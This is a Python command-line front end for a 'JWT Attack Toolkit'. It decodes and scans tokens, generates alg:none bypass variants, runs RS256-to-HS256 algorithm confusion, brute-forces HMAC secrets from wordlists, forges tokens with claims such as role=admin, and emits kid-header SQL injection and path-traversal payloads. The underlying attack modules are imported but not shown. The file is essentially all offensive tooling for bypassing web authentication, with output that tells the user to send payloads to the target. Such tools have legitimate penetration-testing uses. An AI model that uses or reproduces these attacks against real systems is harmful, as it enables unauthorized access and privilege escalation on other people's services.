#!/usr/bin/env python3
"""
jwt_tool.py - JWT Attack Toolkit
Decode, scan, and attack JSON Web Tokens.

Usage:
  python jwt_tool.py decode  <token>
  python jwt_tool.py scan    <token>
  python jwt_tool.py alg-none <token>
  python jwt_tool.py rs256-hs256 <token> --public-key key.pem
  python jwt_tool.py brute  <token> --wordlist rockyou.txt
  python jwt_tool.py forge  <token> --claim role=admin --secret mysecret
  python jwt_tool.py kid-inject <token>
"""
import json
import sys

import click
from rich.console import Console
from rich.panel import Panel
from rich.progress import BarColumn, Progress, SpinnerColumn, TaskProgressColumn, TextColumn
from rich.rule import Rule
from rich.text import Text

console = Console()


def _banner() -> None:
    console.print(Panel(
        "[bold red]JWT Attack Toolkit[/bold red]  "
        "[dim]decode | scan | alg-none | rs256-hs256 | brute | forge | kid-inject[/dim]",
        border_style="dark_red",
        padding=(0, 2),
    ))
    console.print()


def _severity_style(s: str) -> str:
    return {
        "CRITICAL": "bold red",
        "HIGH": "red",
        "MEDIUM": "yellow",
        "LOW": "blue",
        "INFO": "dim",
    }.get(s, "white")


# ─── CLI root ────────────────────────────────────────────────────────────────

@click.group(context_settings={"help_option_names": ["-h", "--help"]})
def cli() -> None:
    """JWT Attack Toolkit - analyze, tamper, and attack JSON Web Tokens."""


# ─── decode ──────────────────────────────────────────────────────────────────

@cli.command()
@click.argument("token")
def decode(token: str) -> None:
    """Decode and pretty-print a JWT (no verification)."""
    _banner()
    from attacks.decode import decode_and_print
    try:
        decode_and_print(token)
    except Exception as exc:
        console.print(f"[red]Error:[/red] {exc}")
        sys.exit(1)


# ─── scan ────────────────────────────────────────────────────────────────────

@cli.command()
@click.argument("token")
def scan(token: str) -> None:
    """Decode a JWT and scan it for common vulnerabilities."""
    _banner()
    from attacks.decode import decode_and_print, scan as _scan
    try:
        decode_and_print(token)
    except Exception as exc:
        console.print(f"[red]Error decoding token:[/red] {exc}")
        sys.exit(1)

    console.print(Rule("[bold]Vulnerability Scan[/bold]"))
    findings = _scan(token)
    for f in findings:
        style = _severity_style(f["severity"])
        console.print(f"  [{style}][{f['severity']}][/{style}]  [bold]{f['title']}[/bold]")
        console.print(f"         [dim]{f['detail']}[/dim]")
    console.print()


# ─── alg-none ────────────────────────────────────────────────────────────────

@cli.command("alg-none")
@click.argument("token")
def alg_none(token: str) -> None:
    """Generate alg:none bypass variants (unsigned tokens)."""
    _banner()
    from attacks.alg_none import generate_alg_none_tokens
    try:
        variants = generate_alg_none_tokens(token)
    except Exception as exc:
        console.print(f"[red]Error:[/red] {exc}")
        sys.exit(1)

    console.print(f"[bold cyan]Generated {len(variants)} variants[/bold cyan]  "
                  "[dim](try each against the target)[/dim]\n")
    for v in variants:
        console.print(f"  [yellow]{v['alg']}[/yellow]  [dim]{v['variant']}[/dim]")
        console.print(f"  [green]{v['token']}[/green]\n")


# ─── rs256-hs256 ─────────────────────────────────────────────────────────────

@cli.command("rs256-hs256")
@click.argument("token")
@click.option("--public-key", "-k", required=True, type=click.Path(exists=True),
              help="Path to the server's RSA public key PEM file.")
def rs256_hs256(token: str, public_key: str) -> None:
    """RS256 -> HS256 algorithm confusion attack.

    Re-signs the token as HS256 using the server's RSA public key as the
    HMAC secret. Works against servers that accept both algorithms and use
    the same key object for both verify() calls.
    """
    _banner()
    from attacks.rs256_hs256 import rs256_to_hs256
    try:
        crafted = rs256_to_hs256(token, public_key)
    except Exception as exc:
        console.print(f"[red]Error:[/red] {exc}")
        sys.exit(1)

    console.print("[bold green]Crafted token (HS256, signed with RSA public key):[/bold green]")
    console.print(Panel(crafted, border_style="green"))
    console.print(
        "\n[dim]If the server accepts this token, it is vulnerable to algorithm confusion.\n"
        "The public key was used as the HMAC secret without algorithm enforcement.[/dim]\n"
    )


# ─── brute ───────────────────────────────────────────────────────────────────

@cli.command()
@click.argument("token")
@click.option("--wordlist", "-w", required=True, type=click.Path(exists=True),
              help="Wordlist to brute-force against (e.g. rockyou.txt).")
def brute(token: str, wordlist: str) -> None:
    """Brute-force the HMAC secret of an HS256 JWT."""
    _banner()
    from attacks.bruteforce import bruteforce_hs256, count_lines

    total = count_lines(wordlist)
    result: dict = {}

    with Progress(
        SpinnerColumn(),
        TextColumn("[bold cyan]{task.description}[/bold cyan]"),
        BarColumn(),
        TaskProgressColumn(),
        TextColumn("[dim]{task.fields[tried]:,} tried[/dim]"),
        console=console,
        transient=True,
    ) as progress:
        task = progress.add_task("Brute-forcing secret…", total=total, tried=0)

        def on_progress(tried: int, found: str | None) -> None:
            progress.update(task, completed=tried, tried=tried)
            if found:
                result["secret"] = found

        try:
            secret = bruteforce_hs256(token, wordlist, callback=on_progress)
        except Exception as exc:
            console.print(f"[red]Error:[/red] {exc}")
            sys.exit(1)

    if secret is not None:
        console.print(f"\n[bold green]Secret found:[/bold green] [yellow]{secret}[/yellow]\n")
        console.print(
            "Forge a token with:\n"
            f"  [bold]python jwt_tool.py forge <token> --secret {secret} --claim role=admin[/bold]\n"
        )
    else:
        console.print(
            "\n[red]Secret not found.[/red] "
            "Try a larger wordlist (rockyou.txt, SecLists/Passwords/Common-Credentials/).\n"
        )


# ─── forge ───────────────────────────────────────────────────────────────────

@cli.command()
@click.argument("token")
@click.option("--claim", "-c", "claims", multiple=True, metavar="KEY=VALUE",
              help="Claim to set, e.g. -c role=admin -c sub=9999. Repeatable.")
@click.option("--secret", "-s", default="",
              help="HMAC secret for re-signing. Leave empty to produce an alg:none token.")
@click.option("--alg", default=None,
              help="Override algorithm header (e.g. --alg none).")
def forge(token: str, claims: tuple, secret: str, alg: str | None) -> None:
    """Forge a JWT with modified claims, re-signed with a known secret."""
    _banner()
    from attacks.forge import forge_token

    new_claims: dict = {}
    for c in claims:
        if '=' not in c:
            console.print(f"[red]Invalid claim:[/red] {c!r}  (expected KEY=VALUE)")
            sys.exit(1)
        k, _, v = c.partition('=')
        try:
            new_claims[k] = json.loads(v)   # parse int/bool/null correctly
        except json.JSONDecodeError:
            new_claims[k] = v

    try:
        crafted = forge_token(token, new_claims, secret=secret, alg=alg)
    except Exception as exc:
        console.print(f"[red]Error:[/red] {exc}")
        sys.exit(1)

    console.print("[bold green]Forged token:[/bold green]")
    console.print(Panel(crafted, border_style="green"))
    if not secret:
        console.print("[dim]Tip: no secret provided - token is unsigned (alg:none). "
                      "Use --secret if the server requires a signature.[/dim]")
    console.print()


# ─── kid-inject ──────────────────────────────────────────────────────────────

@cli.command("kid-inject")
@click.argument("token")
def kid_inject(token: str) -> None:
    """Generate kid header injection payloads (SQL injection + path traversal)."""
    _banner()
    from attacks.kid_inject import generate_kid_payloads
    try:
        payloads = generate_kid_payloads(token)
    except Exception as exc:
        console.print(f"[red]Error:[/red] {exc}")
        sys.exit(1)

    console.print(f"[bold cyan]{len(payloads)} payloads generated[/bold cyan]  "
                  "[dim]- send each to the target and observe the response[/dim]\n")

    for p in payloads:
        console.print(Rule(f"[yellow]{p['name']}[/yellow]"))
        console.print(f"  [dim]Description:[/dim] {p['description']}")
        console.print(f"  [dim]kid value:[/dim]   [red]{p['kid']}[/red]")
        if p['secret'] is not None:
            console.print(f"  [dim]signing secret:[/dim] [cyan]{p['secret']!r}[/cyan]")
        for line in p['notes'].splitlines():
            console.print(f"  [dim]{line}[/dim]")
        if p.get('token'):
            preview = p['token'][:90] + ('…' if len(p['token']) > 90 else '')
            console.print(f"\n  [green]{preview}[/green]")
        console.print()


# ─── entry point ─────────────────────────────────────────────────────────────

if __name__ == '__main__':
    cli()
